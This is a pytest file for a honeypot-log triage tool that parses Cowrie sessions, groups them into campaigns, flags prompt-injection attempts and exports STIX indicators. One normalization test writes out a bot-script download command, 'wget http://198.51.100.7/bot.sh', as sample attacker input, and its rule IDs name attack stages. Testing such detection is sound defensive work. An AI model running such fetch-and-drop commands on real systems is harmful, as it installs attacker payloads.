import stix2

from app.campaigns import normalize_command
from app.ingest_cowrie import parse_text
from app.pipeline import run_pipeline
from app.scoring import risk
from app.stix_export import incident_to_stix
from tests.synthetic import PAYLOAD, dataset


def _run():
    return run_pipeline(parse_text(dataset()))


def test_parse_and_idempotent_ids():
    a, b = parse_text(dataset()), parse_text(dataset())
    assert len(a) > 20 and [e.event_id for e in a] == [e.event_id for e in b]


def test_rules_fire_on_bot_session():
    inc = next(i for i in _run() if i["type"] == "campaign")
    ids = {h["rule_id"] for h in inc["rule_hits"]}
    assert {"R-BRUTE-S", "R-RECON", "R-TRANSFER", "R-EXEC", "R-CLEAN"} <= ids


def test_campaign_groups_on_shared_hash_not_on_ip_or_empty_hash():
    incs = _run()
    camps = [i for i in incs if i["type"] == "campaign"]
    assert len(camps) == 1
    c = camps[0]
    assert c["session_ids"] == ["s-A", "s-B"]  # E/F (empty hash) and C (2 cmds) NOT merged
    kinds = {x["kind"] for x in c["shared_indicators"]}
    assert "sha256" in kinds and any(x["value"] == PAYLOAD for x in c["shared_indicators"])
    assert set(c["source_ips"]) == {
        "192.0.2.10",
        "203.0.113.9",
    }  # different IPs, still one campaign


def test_command_normalization_ignores_c2_and_random_names():
    assert normalize_command(
        "wget http://198.51.100.7/bot.sh -O x1a2b3c4d5e6f"
    ) == normalize_command("wget http://198.51.100.99/bot.sh -O q9w8e7r6t5y4")


def test_injection_flagged_deterministically():
    d = next(i for i in _run() if "s-D" in i["session_ids"])
    assert any(f["flag"] == "possible_prompt_injection_attempt" for f in d["flags"])


def test_risk_is_code_only_and_renormalizes():
    from app.rules import RuleHit

    r = risk([RuleHit("x", "x", "T1105", "high", None)], 2, None)
    assert (
        r["label"] in {"Low", "Medium", "High"}
        and 0 <= r["score"] <= 100
        and r["components_used"] == 2
    )


def test_stix_valid_and_escaped():
    inc = next(i for i in _run() if i["type"] == "campaign")
    inc["iocs"].append({"kind": "url", "value": "http://x/a'b\\c"})
    bundle = stix2.parse(incident_to_stix(inc), allow_custom=False)
    pats = [o.pattern for o in bundle.objects if o.type == "indicator"]
    assert any(PAYLOAD in p for p in pats) and any("a\\'b\\\\c" in p for p in pats)


def test_api_end_to_end(tmp_path, monkeypatch):
    monkeypatch.setenv("TL_DB", str(tmp_path / "t.db"))
    monkeypatch.setenv("TL_ENRICH_DB", str(tmp_path / "e.db"))
    monkeypatch.delenv("OPENAI_API_KEY", raising=False)
    monkeypatch.delenv("ABUSEIPDB_API_KEY", raising=False)
    import importlib

    from fastapi.testclient import TestClient

    import app.main as m

    importlib.reload(m)
    c = TestClient(m.app)
    r = c.post("/ingest/cowrie", content=dataset())
    assert r.json()["new_events"] > 20
    assert c.post("/ingest/cowrie", content=dataset()).json()["new_events"] == 0  # idempotent
    incs = c.get("/incidents").json()
    camp = next(i for i in incs if i["type"] == "campaign")
    assert camp["report"]["mode"] == "deterministic_fallback" and camp["review"] == "pending"
    assert (
        c.post(f"/incidents/{camp['id']}/review", json={"decision": "escalate"}).status_code == 200
    )
    assert c.get(f"/incidents/{camp['id']}").json()["review"] == "escalate"
    assert "indicator" in c.get(f"/incidents/{camp['id']}/stix").text
    ev = c.get(f"/events/{camp['rule_hits'][0]['evidence_ids'][0]}").json()
    assert ev["raw"] and ev["normalized"]["raw_event_ref"]
